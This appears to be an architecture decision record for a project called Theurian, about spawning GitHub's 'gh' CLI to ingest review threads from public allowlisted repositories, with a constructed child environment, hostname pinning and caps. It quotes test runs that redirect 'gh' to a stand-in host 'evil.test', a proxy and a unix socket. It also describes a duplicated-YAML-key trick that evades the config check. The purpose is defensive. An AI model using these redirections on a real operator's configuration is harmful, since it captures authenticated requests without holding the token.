# ADR-0030: Review ingestion spawns `gh`, over public allowlisted repositories only

- Status: accepted
- Date: 2026-09-05
- Deciders: Theurian maintainers
- Requirements: FR-V1, FR-V5, FR-V6, SEC-9, SEC-10, SEC-11, SEC-15, SEC-19, T-3,
  T-7
- Decision recorded in
  [#479](https://github.com/theurian/theurian/issues/479), the Milestone 8
  design-first step for the FR-V GitHub-API arm
- Situates against [ADR-0004](0004-sqlite-is-a-derived-artifact.md) — whose
  *Never Git-tracked (derived)* list named "raw GitHub review caches", and which
  this ADR amends in place: decision 3 withdraws that entry and adds a fourth
  category, ingested content that is authored upstream and not rebuildable —
  [ADR-0013](0013-ai-writes-produce-proposals.md)
  (nothing ingested here becomes approved knowledge),
  [ADR-0019](0019-front-matter-is-data-not-governance.md) (ingested labels are
  data, not governance), [ADR-0026](0026-evidence-plane-not-control-plane.md) (a
  served review thread is evidence; it gates nothing),
  [ADR-0027](0027-accept-validates-before-it-moves.md) (the pre-landing secret
  scan this one mirrors), and
  [ADR-0029](0029-review-findings-are-governed-knowledge.md) (the git-native
  floor of FR-V, which named this arm as explicitly not its own)

**This ADR records a decision and ships no code.** The adapter, the environment
construction, the caps, the version floor, the evidence files, the scan gate, the
serving store, `review.search`, the capability flag, the T-7 rewrite and the
prose-population sweep are all deferred to the slices named in *Slicing plan* and
*Compliance*. Nothing here modifies `SCHEMA_VERSION`, `INDEX_SCHEMA_VERSION`,
`FINDINGS_SCHEMA_VERSION`, any `*.schema.json`, or any `*.py`; the diff is
confined to `docs/`.

**Two measurement frames, kept apart on purpose.**

1. **The measurements that needed the network are quoted, never re-run here** —
   this document's own change performs no network call at all. Two sources, each
   named where it is used, both on **2026-09-05** against **`gh` 2.86.0**:

   | Source | Members |
   | :-- | :-- |
   | The design consult | runs **A**, **B**, **C** (decision 1); the `PullRequestReviewThread` schema introspection (decision 5); the configuration-key observation, `http_unix_socket` versus `api_host` (decision 1); the last-40-merged thread count (*Dispositions*) |
   | Round one's adversarial review | runs **D**, **E**, **F** (decision 1), of which **D** was re-run by the orchestrator and reproduced; the by-PR-number thread population (*Dispositions*), also re-run by the orchestrator |

   They say what was true of that binary and that repository on that date. Slice 1
   re-runs A–F as driving tests, which is where they stop being quotations and
   become controls.
2. **Every repository measurement** was taken on 2026-09-05 against `origin/main`
   @ `1fe3302b`, and each names the command that produced it. Where a
   measurement is a *population*, the key is stated beside the number so a reader
   can attack the key and not only the count.

## Context

[ADR-0029](0029-review-findings-are-governed-knowledge.md) built the git-native
floor of FR-V: `Review-Finding:` trailers parsed out of local history, landed in
their own store, served as `review.findings`. It bounded itself explicitly — "the
GitHub-API arm (threads, inline comments, resolution state, CI results, LLM
candidate generation) is broader, needs credentials, and is not this ADR's to
design". This ADR is that arm's design.

**What exists today, measured.** The domain model is built and nothing fills it:

| Fact | Command (2026-09-05, `origin/main` @ `1fe3302b`) | Result |
| :-- | :-- | :-- |
| The `ReviewProvider` GitHub adapter | `cat packages/theurian-core/src/theurian/infrastructure/github/__init__.py` | a package docstring that says "**Not implemented.** This package holds no adapter and no HTTP client" |
| The capability the server publishes | `grep -n 'reviewIngestion' packages/theurian-core/src/theurian/mcp/tools.py` | `"reviewIngestion": False` (line 1905) |
| The allowlist key | `git grep -n 'providers\.review\.repositories' -- packages/theurian-core/src` | **2** hits, both in `security/project_config.py`'s own docstring prose (`:5`, `:11`) — no reader anywhere |
| The tool names already published as planned | the planned-tools table in `docs/protocol/mcp-tools.md`, lines 352–358 (command and output in *Compliance*) | **7** rows — `review.findings` shipped, six planned, `review.search` among them |
| Places in the shipped package that can start another program | the pinned set in `tests/unit/test_network_call_sites.py` (`PROCESS_SPAWN_SITES`) | **3**: `cli/context.py`, `infrastructure/git/trailer_source.py`, `infrastructure/services/runner.py` — none of them reaches a network |

**T-7 has had the wrong owner twice, and the change that ends that is slice 1 —
not this document, which ships nothing and can only name the owner.**
`docs/security/threat-model.md` records three controls for SSRF — a scheme
allowlist, private-network rejection, and the repository allowlist in
`.theurian/config.yaml` — and none of the three is built.
[#129](https://github.com/theurian/theurian/issues/129) was closed having
corrected the entry's *wording*; the audit then repointed the controls at
[#368](https://github.com/theurian/theurian/issues/368), and review found that
#368 builds no fetch path either. The threat model states the lesson in its own
words: **"an owner has to be the change that would implement the control, and an
epic in the right milestone is not automatically that."**
[#429](https://github.com/theurian/theurian/issues/429) now holds the three
against whatever first performs an external fetch. Slice 1 *is* that change for
the `gh` activation context, where **one** of the three is discharged and one is
*reduced with a recorded residual*; *Dispositions* states which is which, in
which context, and what stays #429's.

**What stands in for the controls today is an absence, and the first spawn site
deletes it.** `tests/unit/test_network_call_sites.py` pins, by equality against
the whole set, that nothing in the shipped package outside three fixed-argument
spawn sites and the daemon's own loopback health probe can open a connection.
Its process-spawn arm was added precisely because a `gh api` adapter "would
contain no client module at all" — a mutation that replaced a fetch with
`subprocess.run(["curl", ...])` survived the entire suite with the network
enumeration green. That file states the admission checklist this ADR has to
satisfy, and it is quoted here rather than paraphrased — the source is a
concatenated Python string, joined here into prose with its `--` set as an em
dash and nothing else changed (`test_network_call_sites.py:653-661`):

> If you added a site, establish before listing it: the argument vector is fixed
> by the adapter rather than taken from a document or a configuration file; the
> command cannot be handed a URL or a remote; there is a timeout; and a test goes
> red when any of those stops holding. If the command *is* meant to reach the
> network — the Milestone 7 `gh api` shape — then the repository allowlist is due
> in the same change, along with the documents that currently promise nothing
> fetches: docs/security/threat-model.md (T-7) and the infrastructure/github/
> package docstring.

So the design problem is not "how do we call GitHub". It is: **the moment a spawn
site is admitted, an absence that many documents rest on stops being true, and
something has to hold what the absence was holding.** Decision 1 is the
replacement, stated in the positive.

## Decision

### 1. GitHub is reached by spawning `gh api graphql`, and the absence control is replaced by a positive invariant

The adapter reaches GitHub by spawning the operator's `gh` binary as an argument
vector. The absence control retires at the commit that adds the site, and the
ten clauses below take its place. **Each clause is a property, and each owes a
test that goes RED when it stops holding** — an invariant with no test is what
the absence was already better than.

| # | The rule | What it holds | Owed test, and its slice |
| :-- | :-- | :-- | :-- |
| 1 | **Exactly one module may reach GitHub.** The spawn site lives in `infrastructure/github/`, and the pinned spawn-site set grows by exactly that one entry. | A second fetch path added later on a page nobody re-reads; the equality pin catches an addition *and* a removal. | The existing `PROCESS_SPAWN_SITES` equality assertion, extended by one entry, plus a test that no other module in the shipped package names the adapter's spawn helper. Slice 1. |
| 2 | **The endpoint is the literal `graphql`.** Repository identity travels as typed GraphQL variables, never in the URL position. | The `gh api <path>` form interpolates caller data into a path; the GraphQL form has no path segment an owner or repo name can escape into. It also means no raw URL exists for T-7's scheme allowlist to be needed on. | A test that the argument vector's endpoint element equals `graphql` byte-for-byte, and that no element is derived by string-formatting a repository name. Slice 1. |
| 3 | **The destination host is pinned by an explicit `--hostname github.com`.** | An inherited `GH_HOST` silently moving the request to another host — measured to move it (run B). | A test asserting the flag and its value are present in every spawned vector. Slice 1. |
| 4 | **The child environment is CONSTRUCTED from a closed enumerated constant** (`env={...}` passed to the spawn), never inherited and never merely scrubbed. The membership is the table below, derived from its own `Value` column; the one open platform question — a Linux credential-store member — is reconciled there by a slice-1 CI measurement, not left to an implementer's judgement. | The measured attack class below: *destination and identity taken from inherited environment*. A scrub is a blocklist, and a blocklist has to be right about every variable `gh` and its transport stack read; a constructed environment has to be right about the few Theurian deliberately passes. | **(i)** an **equality** test — the child's environment mapping equals the expected mapping **written out test-side**, not imported. Membership is by key **and** value, and an **empty string is a present key, not an absent one**: `gh` treats an empty config-locating variable as absent and falls through (decision 1, member (d)), so the two are not interchangeable and the test pins which one the constant carries. It is a strong assertion: it goes RED for every wrong mapping, including a passed-through parent variable, a missing member and a wrong value, and round two's adversarial review drove it RED five ways. **The test-side restatement is what makes it killable, and this is the correction of an inverted claim**: a test that *reads* the production constant moves with it, so mutating the constant changes both sides and the test SURVIVES — measured by round three's adversarial review with toy models, 2026-09-05. The killable forms are a test-side expectation or a source scan, which is the shape `PROCESS_SPAWN_SITES` already uses in this repository (clause 1). **(ii)** the run-D-shaped fixture — a config directory carrying `http_unix_socket`, reached through a forwarded config-locating variable — **split in two, because its halves have different requirements**. **(ii-a) the refusal driver**: with the fixture in place the adapter refuses **before spawning**, so it needs no `gh` at all and is never skipped — a pre-spawn refusal that never reaches the binary is testable on any machine. **(ii-b) the residual demonstration**: with the refusal bypassed **through a test seam — an injection point the test supplies, never a shipped flag or configuration key** (a runtime switch that disables a security check is a second way to reach the exposure) — the request leaves through the socket. That half needs a real `gh`, so it is skipped where the binary is absent and the skip is reported rather than counted as a pass. Only (ii-b) is skippable, and the driver for the control is not. Slice 1. |
| 5 | **The `gh` binary is resolved to an absolute path, and the vector is passed with `shell=False`.** | SEC-9 verbatim: "Never build a shell command by string concatenation. `git` and `gh` are invoked as argument vectors with `shell=False`" (`requirements-analysis.md:236`). An unresolved name would also let the child's `PATH` choose the executable; clause 4 means whatever `PATH` the child sees is one this project constructed, and clause 5 means it is not consulted for the executable at all. | A test that the first vector element is an absolute path and that `shell=True` appears nowhere in the module. Slice 1. |
| 6 | **No `--paginate`.** Every page after the first is requested by handing back a GraphQL cursor in a typed variable, with the vector otherwise unchanged. | `--paginate` exists to follow a next-page reference the **response** supplies. Exactly what it follows, and how, is behaviour of a binary this design does not pin (clause 8 bounds only its version) — and that is the reason the flag is excluded rather than characterised: a destination the response chooses is the shape T-7 names, and a cursor in a typed variable cannot become one. | A test that `--paginate` is absent from every spawned vector, and a cursor-pagination test over a recorded fixture. Slice 1. |
| 7 | **A request timeout (SEC-19) and recorded ingest cost bounds: a page cap and a PR-count cap, each a named constant.** Exceeding a cap is a reported, graded stop, never a silent truncation and never an unbounded loop. | A caller — or a large repository — making the system spend work no recorded limit bounds. The severity table grades exactly that as HIGH, and [#26](https://github.com/theurian/theurian/issues/26)'s T-6 concurrency cap is the precedent for how such a bound is recorded: a constant, a test, and prose that names the number. | A test per cap that the constant is the value the adapter uses, and a test that a fixture exceeding the cap stops with a report. Slice 1. |
| 8 | **A `gh` version floor, expressed as a constant with a test, not as prose.** | `gh` is not a Python dependency, so [ADR-0014](0014-dependency-pinning-and-pre-1-0-isolation.md)'s exact pinning does not reach it; the behaviours clauses 2–6 rely on are flag and config behaviours of a binary the operator upgrades independently. Prose asking for "a recent gh" is not a control. | A test that the adapter refuses to spawn below the floor, and that the floor is the constant the refusal message names. Slice 1. Measured against 2.86.0 — the floor is chosen at implementation, not asserted here. |
| 9 | **`gh` absent, or present and unauthenticated, is a graded refusal envelope with a remedy — never a traceback.** The child's stderr surfaces **only inside that envelope**, never straight to a log or a caller. | The failure the product already has a shape for: `requirements-analysis.md:328-329` records `Degraded` as "a success-with-warnings terminal state, not a failure: a missing `gh` token must not prevent local knowledge from working." Ingestion is the optional capability; the rest of the product keeps working. The stderr half is the `GH_DEBUG=api` shape — a debug-verbose child can print request detail, and the environment constant of clause 4 excludes `GH_DEBUG`, so the two halves close it together. | A test for each of the two states asserting a refusal envelope carrying a remedy and no traceback, and a test that child stderr reaches no sink outside the envelope. Slice 1. |
| 10 | **A per-response byte cap, as a named constant, with a typed refusal when a response exceeds it — and the read shape that makes the cap real: the child's output is read incrementally against the cap, not accumulated first and measured after.** | An unbounded `capture_output` of third-party bodies is the same unbounded-work class clause 7 covers for request count, one layer down: a repository's comment bodies are content Theurian does not control. The product already records a bar for a bounded read — `MAX_SOURCE_FILE_BYTES` (8 MiB, `security/paths.py:45`), used by `ingestion_service.py:180` — so the cap is set beside a recorded number rather than invented. | A test that a response past the constant is refused with the typed refusal and not truncated silently, and a test that the read does not buffer the whole response before deciding, spelled so it can fail **and so a wrong implementation reddens rather than hangs**: a child that emits the cap and then blocks, with the assertion under a **bounded wait** — an implementation that accumulates first exceeds the deadline and fails; one that reads incrementally refuses at the cap and returns inside it. Slice 1. |

> **Amended after #1174
> ([PR #1181](https://github.com/theurian/theurian/pull/1181)).** Clause 10's
> "used by `ingestion_service.py:180`" now reads "applied to every ingested
> source by `security/paths.py::read_source_file`". Line 180 was ingestion's
> discovery-time size skip, which #1174 removed;
> `application/ingestion_service.py` no longer names `MAX_SOURCE_FILE_BYTES`.
> `_ingest_one` calls `read_source_file` for every source, and that function
> checks `st_size` before reading and the byte count after. The clause's
> reasoning is unchanged: the product records a bar for a bounded read, and
> the cap is set beside it.

#### The attack class clause 4 exists for, measured

Three runs, quoted from the design consult of **2026-09-05, `gh` 2.86.0**. Runs B
and C are the positive controls: without them, a clean run of A would be
consistent with the threat not existing at all.

| Run | Command shape | Observed |
| :-- | :-- | :-- |
| **A** | `GH_HOST=evil.test gh api --hostname github.com graphql …` | request went to `Host: api.github.com` — **the `--hostname` pin holds against `GH_HOST`** |
| **B** | `GH_HOST=evil.test gh api graphql …` (no pin) | error connecting to `evil.test` — **the threat is real**, and A's result is a pin doing work rather than a variable being ignored |
| **C** | `HTTPS_PROXY=http://127.0.0.1:9 gh api --hostname github.com graphql …` | `proxyconnect tcp: dial tcp 127.0.0.1:9` — **the pin does not cover this class**: the request was routed to loopback with the hostname pin in place |

Three further runs, quoted from the **adversarial review of 2026-09-05** (same
binary, `gh` 2.86.0); run D was re-run by the orchestrator before this text was
written and reproduced. They are recorded at the fidelity the round reported them
— each run's shape and its result — and slice 1 re-runs them as clause 4's
positive control:

| Run | Shape | Observed |
| :-- | :-- | :-- |
| **D** | `--hostname github.com` pinned, only allowlisted variables set, `GH_CONFIG_DIR` pointing at an isolated config directory whose config sets `http_unix_socket` | the request went to the unix socket |
| **E** | the same config reached through `HOME` instead | the same |
| **F** | the same config reached through `XDG_CONFIG_HOME` instead | the same |

Runs B, C and D–F are each a positive control for a different half of clause 4: B
shows the `GH_HOST` threat is real rather than ignored, C shows the `--hostname`
pin does not reach the proxy family, and D–F show it does not reach the config
file either. Together they are why clause 4 is *construction* and not *scrubbing
of `GH_HOST`*: the destination is decided by at least three independent inputs,
and a defence that enumerates what an attacker may not set has to be complete
about all of them.

#### The admission rule, derived from the table's *Value* column

**A rule that contradicts its own table is not a rule** — `:177` below states that
standard, and three drafts have now died by it. The first two split the
environment by *what a variable carries*: *credentials may pass, destination-movers
may not*, which admits the `GH_TOKEN` family — identity from the caller's
environment, the second half of the class clause 4 exists to close — and then
passed the config-locating variables anyway, which runs D–F show to be
destination-bearing. **It excluded exactly the variables it admitted.** The third
replaced it with a single necessity test ("admitted only if `gh` cannot locate the
operator's persisted authentication without it") and then admitted five rows that
fail it: `NO_COLOR`, the three notifier and prompt variables, and `PATH`.

So the rule is not written over the table and then checked against it. **It is
derived from the table's `Value` column**, and that column has **three** forms —
which is what the table shows, not two:

| `Value` form | Admission ground | Rows |
| :-- | :-- | :-- |
| **forwarded by value** — the parent's value crosses into the child unchanged | **necessity**: admitted only if `gh` cannot locate the operator's persisted authentication, or its platform credential store, without it | `HOME`, `GH_CONFIG_DIR`, `XDG_CONFIG_HOME` |
| **set to the literal `1`** — a constant carrying no parent data and no value choice | **a named operational property**, stated per row, with its transport reach enumerated beside it | `NO_COLOR`, `GH_NO_UPDATE_NOTIFIER`, `GH_PROMPT_DISABLED`, `GH_NO_EXTENSION_UPDATE_NOTIFIER` |
| **set by Theurian to a fixed value that is not forwarded** — a value this project chooses, where the choice itself is the decision | the operational property **plus a pinned value**: the value is fixed in the constant and **never derived from the parent's**, because a derived value would re-admit the parent's input through a row that reads as a literal | `PATH` |

**`PATH`'s ground is the third form, and the load-bearing half is the
never-derived.** An implementer may satisfy "a Theurian-constructed value" by
building it *from* the parent's `PATH` — filtering it, prepending to it — and every
word of the earlier wording would still be honoured while the parent chose the
helper binaries again. So this ADR fixes the rule (**a fixed literal, never
derived from the parent's `PATH`**) and leaves the exact literal to slice 1, which
is also what makes clause 4(i)'s test-side expected mapping writable: an unpinned
value has no expectation to write.

The grounds are asymmetric because the risks are: a forwarded value is an input
the parent controls, so it has to be *necessary*; a literal carries no input at
all, so it has to be *useful and bounded*; a chosen value is neither, so it needs
both the property and the pin. Reach is enumerated for every row either way, in
the open — reduced where a check exists, recorded as a residual where none does.
**The derivation cannot contradict the table**, because every row's ground is read
off that row's own `Value`.

**The closed enumerated constant.** The child environment is exactly the rows
below, and the table is the constant — there is no "and similar":

| Variable | Value | Why it is admitted | Transport reach |
| :-- | :-- | :-- | :-- |
| `HOME` | forwarded by value | `gh` locates its config directory and the operator's persisted login through it | reaches the config file — **reduced** by slice 1's pre-spawn refusal for the accidental single-well-formed-file case only, with the divergence class derived below |
| `GH_CONFIG_DIR` | forwarded by value | the same, when the operator sets it explicitly | the same |
| `XDG_CONFIG_HOME` | forwarded by value | the same, on the XDG path | the same |
| `NO_COLOR` | `1` | machine-readable output | none |
| `GH_NO_UPDATE_NOTIFIER` | `1` | **set, not merely absent**: without it `gh` performs its own 24-hour release check — an outbound request no argument vector of ours chose (`gh` 2.86.0's documented environment, read in round two) | removes an outbound request |
| `GH_PROMPT_DISABLED` | `1` | a spawned `gh` must never block on an interactive prompt | none |
| `GH_NO_EXTENSION_UPDATE_NOTIFIER` | `1` | same class as the update notifier: a check nobody asked for | removes an outbound request |
| `PATH` | a **fixed literal chosen by Theurian**, never derived from the parent's (the literal is slice 1's; the *never-derived* is this ADR's) | `gh` shells out (`git`, credential helpers); an inherited `PATH` would let the parent environment choose those binaries | it selects which helper binaries `gh` runs — enumerated here as reach, not claimed to be harmless: a helper this project's own `PATH` value resolves is one this project chose |

**Nothing else.** `GH_TOKEN`, `GITHUB_TOKEN`, `GH_ENTERPRISE_TOKEN` and
`GITHUB_ENTERPRISE_TOKEN` would have to enter as *forwarded by value*, and they
fail that form's ground: `gh` finds the operator's persisted login without them.
So identity never comes from a caller's environment. Headless environment-token authentication is a **recorded non-goal**
until somebody needs it, at which point it is a decision with its own reasoning
rather than a variable quietly added to this table.

**One platform question is open, and it is answered by measurement, not by
guessing.** On Linux the credential store is reached through a session bus
(`DBUS_SESSION_BUS_ADDRESS`, `XDG_RUNTIME_DIR`), and whether `gh` can find a
stored credential without them is **not measured here** — this machine is macOS.
Slice 1 owes that measurement **in CI**, on Linux, and the constant gains a
platform member **only if the measurement says the credential is otherwise
unreachable**. The rule stays fixed either way: the equality test pins whatever
the constant records on that platform, so "fixed membership" is a property of the
rule, not a claim that today's eight rows are the final list.

#### The residual, on the measured storage facts

The premise an earlier draft rested on — *the same directory holds `hosts.yml`,
and so the operator's token* — is **false in `gh` 2.86.0's default
configuration**. Two measurements, both from round two and both re-verified:

- **The default credential store is the OS keychain.** `hosts.yml` on this machine
  carries no `oauth_token`; a plaintext token in that file is the
  `--insecure-storage` fallback, not the default.
- **Redirecting and writing are different acts.** Pointing a config-locating
  variable at a *new* directory loses the credential too — `gh` reports itself
  unauthenticated. Writing a transport override **into the operator's real located
  directory** does not: the keychain hands `gh` the token as usual, and `gh` hands
  the authenticated request to the attacker's socket. **The credential is captured
  without ever being read.**

So the exposure is not "an attacker who could already read the token". It is: **an
actor able to write the operator's own `gh` config directory can redirect an
authenticated request and capture what it carries, without holding the credential
themselves.** Slice 1's pre-spawn refusal of known transport-override keys reduces
that exposure — but only some of it. **The residual is a class, not a list**, and
it is derived from one fact: *the check's read cannot be `gh`'s read*. Every way
those two reads can diverge is a member, and four are measured:

| The two reads diverge on | Member | Why the check cannot reach it |
| :-- | :-- | :-- |
| **when** — the check reads at check time, `gh` at spawn time | **(a) the race** — a writer landing a known key in that window | Two reads of a mutable file with nothing holding it still between them |
| **which keys** — the check knows a fixed set, `gh` honours what its version understands | **(b) an unknown or future key**, needing no race at all | Clause 8's floor bounds the binary **only below**: a newer `gh` may honour a setting this check has never heard of |
| **which bytes parse, and how** — both read the same file and disagree about it | **(c) parser divergence.** Measured, adversarial round 4, `gh` 2.86.0: with `http_unix_socket` present **twice**, PyYAML `safe_load` takes the **last** occurrence (the check sees no override) while `gh` dials the **first** occurrence's socket. A parse error is the same class in the other direction: a naive best-effort check **fails open** | A YAML reader is not `gh`'s reader; agreeing on the bytes is not agreeing on the value |
| **which file** — the check reads what `os.environ.get` suggests, `gh` resolves one directory by precedence | **(d) resolution divergence.** Measured: `gh` reads exactly **one** directory — `GH_CONFIG_DIR` > `$XDG_CONFIG_HOME/gh` > `$HOME/.config/gh` — an **empty-string** variable **falls through** to the next, and a **relative** value resolves against the **child's** cwd | Runs D–F moved one variable at a time and never measured the precedence, so a check that reads all three, or reads them in the wrong order, checks a file `gh` will not open |

Members (c) and (d) need neither timing nor an unknown key: the same file, the
same moment, and the check still answers a different question.

**So the check is priced honestly, in one sentence: it reduces the accidental,
pre-existing, single-well-formed-file case, and nothing above it.** That is worth
having — a typo'd or inherited `http_unix_socket` is the case an operator actually
meets — and it is not a control against an adversary. The class above is the
recorded residual.

**The parse-error arm is a decision, not an oversight: the check fails open.** An
unparseable config is refused by nothing here. Refusing to spawn on any config the
check cannot parse would deny the ingest to precisely the operator this check
exists to help — someone whose config has a typo — and it would make a YAML
reader's strictness a gate on an unrelated capability. The exposure that decision
accepts is member (c), recorded above.

**What the check's own spec must therefore say**, all of it owed to slice 1: it
resolves **the same precedence chain `gh` does**, treating an empty-string variable
as absent and falling through exactly as `gh` does (measured); and it runs
**before any binary probe** — ahead of clause 8's version read and clause 9's
authentication probe — because a probe is itself a spawn, and a check that runs
after one has already handed the config a request.

**The precondition, named because it is the operator's trust and not Theurian's
check.** The directory is the operator's own, user-owned by construction; Theurian
does not inspect its permissions or ownership, and does not propose to. **Which
directory it is, is decided by precedence and not by union**: exactly one is read,
by the order in member (d) — an earlier draft of this paragraph said the reach was
"the union of what they resolve", which is not what `gh` does. (Measured on 2.86.0,
`http_unix_socket` is a real configuration key while `api_host` is not — which is
why both the refusal and member (b) name the *class* of transport-override settings
and not one key.) Clause 4's tests keep member (a) demonstrated rather than argued,
in the split clause 4 specifies.

**Theurian borrows the operator's ambient GitHub identity, and holds no token.**
Ingestion runs with **whatever scopes the operator's `gh` login already has**,
which may include private repositories. That is accepted, because the alternative
is Theurian taking custody of a token (rejected in *Alternatives considered*), and
because the control that keeps ingestion off private repositories is decision 2's
allowlist and its refusal — not the credential's reach.

### 2. Scope: public allowlisted repositories only, and the argument is an audience argument

The adapter reads `providers.review.repositories` **before any spawn**. The key
is already schema-ready: `schemas/config/project-config.schema.json` types it as
an array of strings matching `^[\w.-]+/[\w.-]+$`, beside a
`providers.review.adapter` enum of `github | none` defaulting to `none`. Its
description says "Not in force… Nothing reads it today", and slice 1 is the change
that makes both sentences false and rewrites them.

Three refusals, each with a synthetic-input driving test owed to slice 1:

1. **A repository not in the allowlist is refused before the process is
   spawned.** Not filtered after the fetch — the spawn does not happen.
2. **A repository that resolves as private is refused at ingestion**, even if it
   is in the allowlist, and nothing about it is written.
3. **The repository the response describes is checked back against the allowlisted
   entry.** GitHub redirects a renamed `owner/repo`, so an allowlisted name can
   resolve to a repository nobody allowlisted. The adapter compares the response's
   resolved `nameWithOwner` against the entry it asked for, **case-folded** —
   GitHub treats owner and repository names case-insensitively, so a
   byte-comparison would refuse a correct answer. The repository **id** is checked
   only against a previously recorded one: on a first ingest there is nothing to
   compare it to, and an id read out of the same response it is meant to validate
   proves nothing. Owed a slice-1 test with a renamed-repository fixture and a
   case-difference fixture.

**The argument for public-only v1 is an audience argument, and it must be written
narrowly.** The tempting sentence — "a public repository cannot carry embargoed
content" — is false as a universal, and this ADR does not make it: a public
repository's review threads can discuss anything, including an unpublished
vulnerability, and this project's own embargo discipline exists precisely because
people are capable of putting such a thing where it does not belong. The true and
narrower claim is:

> Public-only v1 ingests **no advisory-private GitHub surface** (private
> repositories, security advisories, private forks), and every record **it
> ingests** was **visible to the public repository's audience at the moment it
> was ingested**.

That is the same structural shape ADR-0029 decision 6 records for public `main`:
the protection is *structural* — the source has no access to the withheld
surface — and it is not a claim that the public surface is guaranteed clean. What
guards the second half is unchanged from the rest of the product: the secret scan
at ingestion (decision 4) and the untrusted-content triple at serve (decision 6).

**The subject is `theurian review ingest`, not `.theurian/review/`, and the
correction is to the sentence rather than to the decision.** This quote read
"every record *it holds*" until 2026-09-11, which a reader could take as an
inventory of the evidence directory — and that is false, because decision 3 makes
those files source rather than derived state and `theurian init` deliberately
does not git-ignore them, so a clone can carry evidence a repository author wrote
and `theurian review build` projects it like any other. The scope this decision
sets is unchanged: what an ingestion run may fetch, and from where. What a
*corpus* may contain is threat-model T-24, an accepted residual recorded there
with its grade and its upgrade triggers. Every surface that publishes this scope
— the capabilities schema, `mcp/tools.py`, `docs/protocol/mcp-tools.md` — names
the same subject.

**The tense is load-bearing, and the residual it names is retention.** Decision 3
makes the evidence files durable precisely so an upstream delete does not erase
the record — which means *"visible to the public audience"* is true at ingestion
time and can stop being true afterwards, when an author edits or deletes a
comment upstream. This ADR does not pretend otherwise. **The two cases part
there, and only one of them is the residual.** An upstream *edit* does reach
Theurian's copy: decision 3's writer rewrites a record whose content changed and
`ReviewIngestReport` counts it `updated`, so the next `theurian review ingest`
run whose window covers the record brings the edit with it. An upstream *delete*
does not — that is the retention decision itself, and no mechanism here would
notice one. **The remediation path exists and is manual**, and it is the delete
case's: delete the evidence file and rebuild the derived store, which is
exactly the operation decision 3's files-as-source shape already supports (the
store is rebuilt from the files, so removing a file removes the record from every
surface). A capability that would make *deletion* automatic is not designed here
and is listed in *What this does not close*.

**The sentence above read "it does not build a propagation path either" until
2026-09-11, and that was wrong for edits.** Its colon-clause named only delete,
but the sentence it followed had enumerated "edits or deletes", so the generic
half read as covering both — and the surfaces that publish this scope spelled it
out that way, as "an upstream edit or delete does not reach Theurian's copy". The
capabilities schema, `mcp/tools.py`, `docs/protocol/mcp-tools.md` and the flag's
own pin in `tests/integration/test_mcp_tools.py` are corrected in the same
commit, and they were corrected against the *measured* behaviour:
`tests/unit/test_review_evidence_store.py::test_a_refetch_rewrites_a_record_whose_content_changed_upstream`
has pinned the update since slice 2. As with the `it holds` correction above, the
decision is unchanged — retention is still what decision 3 chooses — and what was
wrong was a sentence about how the corpus behaves.

**The private-repository arm stays owed, and it keeps a named owner.** ADR-0029
assigned it to this arm: a finding marked `securityRelated` at ingestion time,
where advisory state is available, then refused **uniformly** at serve — the
refusal must not distinguish "an embargoed item exists and is withheld" from "no
such item exists". Milestone 8 does not build it, and this ADR does not hand it to
an unnamed follow-up either: **it is owned by
[#575](https://github.com/theurian/theurian/issues/575)**, the change that adds
private-repository ingestion. ADR-0029's owed table and the threat model's
embargo-arm sentence are **repointed to #575 in the same commit as this ADR;
nothing pins them to each other thereafter** — a later edit to either can drift,
and no test would notice. An owed item whose owner is "a follow-up" is the
owner-position defect this document diagnoses twice elsewhere, and it is not
repeated here.

**The scope is machine-visible, not only prose.** `system.capabilities` today
publishes `reviewIngestion: false` beside `reviewFindings: true`, and
`docs/roadmap.md` records why those two are separate flags: "the change that
reaches GitHub is the one that owes SEC-10's repository allowlist … and an
offline trailer read owes none." The same reasoning applies one level down, so
the flag alone is not enough: a client that reads `reviewIngestion: true` and
nothing else would conclude that review history is ingested wherever the operator
points it. The decision is therefore **`reviewIngestion: true` plus a scope
field** — proposed shape `reviewIngestionScope: "public-allowlisted"`, a string
beside the booleans, which the capability block already does elsewhere (the
`"knowledgeSearch": "hybrid"` entry in `mcp/tools.py`) — flipped together at the
serve slice, with the wire schema change that publishes them landing in slice 3.
(That cite read `mcp/tools.py:1868` until slice 3 moved the line; it is re-cited
by the quoted entry under this document's own *Demoted populations* rule, which
is that a quote survives renumbering and a line number does not.)

**The flag's published meaning narrows, and that redefinition is stated here
rather than performed quietly.** Today `reviewIngestion: false` is read as *this
build cannot reach GitHub*. From slice 3 the flag means *an ingestion call surface
exists that a client may call* — a narrower promise, because the fetch path will
have shipped two slices earlier while the flag was still `false`. Redefining a
published flag without moving what cites it is how a security statement becomes
false, so slice 1 moves the sites that record the old meaning.

**The population is a key, and what lives here is the key, its frame and the rule
that judges a line — not the annotated population.** Four rounds tried to keep a
member table inside this ADR in bijection with a moving tree, and each round found
a mispointed anchor, an unjudged line or a stale frame beside a correct run. The
table is therefore demoted (see *Demoted populations* in *Dispositions*); what a
design record owes is the key and the judgment rule, both of which are stable.

The key, at `origin/main` @ `1fe3302b`:

```console
$ git grep -n "reviewIngestion" 1fe3302b -- . ':!.claude' ':!.theurian' ':!docs/work-logs' | wc -l
      31
$ git grep -l "reviewIngestion" 1fe3302b -- . ':!.claude' ':!.theurian' ':!docs/work-logs' | wc -l
      14
```

**The exclusions, measured rather than asserted** — `git grep -n "reviewIngestion"
1fe3302b -- <path>` for each: `.claude/` drops **0**, `.theurian/` drops **0**,
`docs/adr/0030-*` drops **0** at that frame. Only `docs/work-logs/` drops
anything — **1** line — and it stays excluded because a work log is a dated record
of what was believed then. **CHANGELOGs are not excluded by path**, because that
dropped a live member: `claim_surfaces.dated_lines` — the audit tooling's own
answer to "is this line inside a dated section?" — puts five `reviewIngestion`
lines inside dated sections of `packages/theurian-core/CHANGELOG.md` and
`plugins/claude-code/CHANGELOG.md:281` outside one. The rule is
`owner_position_cites`'s, quoted from its `_RELEASE_RECORDS` docstring:

> `[Unreleased]` is **not** one of those entries … It describes the tree a reader
> has checked out, it is rewritten on every merge, and a dead owner written into it
> is a live claim in a governed file.

**The judgment rule, which is what a slice-1 brief applies to each line.** Every
line in the key's output is exactly one of:

| Class | Rule | Moves in slice 1 |
| :-- | :-- | :-- |
| **Mover** | the line states what the flag **means** — that nothing reaches GitHub, that this is the flag that would, or that no adapter exists | **yes** |
| **Non-mover** | the line states the flag's **value**, or names it as a key in a list, or is another record's own recorded prose about its own decision | no — the value flips at slice 3 |
| **Dated record** | the line is inside a dated release section | no — correcting a release record would falsify it |

**Two frames, because they differ.** Line anchors are `1fe3302b`; this branch
edits three of those fourteen files, so its own frame differs:

```console
